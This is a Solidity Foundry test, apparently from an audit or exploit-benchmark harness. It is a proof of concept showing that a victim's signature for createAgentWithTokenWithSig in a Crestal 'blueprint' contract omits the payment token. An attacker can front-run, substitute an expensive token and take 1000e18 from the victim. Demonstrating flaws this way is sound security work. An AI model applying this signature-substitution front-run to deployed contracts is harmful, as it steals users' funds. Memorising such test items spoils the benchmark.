// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_558_L11_r2 is ExhibitHarness {
    MockERC20 public expensiveToken;

    function _setup() private {
        expensiveToken = new MockERC20();
        _measureToken(address(expensiveToken));

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.addPaymentAddress(address(expensiveToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setCreateAgentTokenCost(address(expensiveToken), 1000e18);

        address victim = vm.addr(0xA11CE);
        mockToken.mint(victim, 10_000e18);
        expensiveToken.mint(victim, 10_000e18);
        vm.startPrank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        expensiveToken.approve(address(blueprint), type(uint256).max);
        vm.stopPrank();
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_victim_extra_approval", 1);

        _setup();

        address victim = vm.addr(0xA11CE);
        _victim(victim);
        _protocol(address(blueprint));

        // Victim signs intent: create agent paying with mockToken (100e18).
        // tokenAddress is NOT covered by the digest.
        string memory proposal = "proposal";
        string memory url = "https://app.crestal.network";
        (bytes memory sig, ) = generateSignature(projectId, proposal, url);

        address attackerA = makeAddr("attackerA");
        address attackerB = makeAddr("attackerB");
        _attacker(attackerA);
        _attacker(attackerB);

        uint256 victimExpensiveBefore = expensiveToken.balanceOf(victim);
        uint256 victimCheapBefore = mockToken.balanceOf(victim);

        // Attacker A front-runs: same victim signature, but substitutes
        // tokenAddress = expensiveToken (1000e18 instead of intended 100e18).
        vm.prank(attackerA);
        blueprint.createAgentWithTokenWithSig(projectId, proposal, address(0), url, address(expensiveToken), sig);

        uint256 victimExpensiveAfter = expensiveToken.balanceOf(victim);
        uint256 victimCheapAfter = mockToken.balanceOf(victim);

        // Harm: victim was charged 1000e18 in the attacker-chosen token,
        // and never paid via the token they actually intended.
        assertEq(victimExpensiveBefore - victimExpensiveAfter, 1000e18, "victim not charged substituted token");
        assertEq(victimCheapBefore, victimCheapAfter, "victim should not have paid intended token");

        // Attacker B attempts to replay the same signature with a different
        // tokenAddress. projectId uniqueness blocks the second use, but the
        // front-run substitution above already caused the harm.
        vm.prank(attackerB);
        try blueprint.createAgentWithTokenWithSig(projectId, proposal, address(0), url, address(mockToken), sig) {
            // If replay succeeds, victim is charged again.
            assertTrue(mockToken.balanceOf(victim) < victimCheapBefore, "replay charged nothing");
        } catch {
            // Replay blocked by projectId-exists; front-run harm already asserted.
        }

        _impact("victim_loss_amount", 1000e18);
    }
}
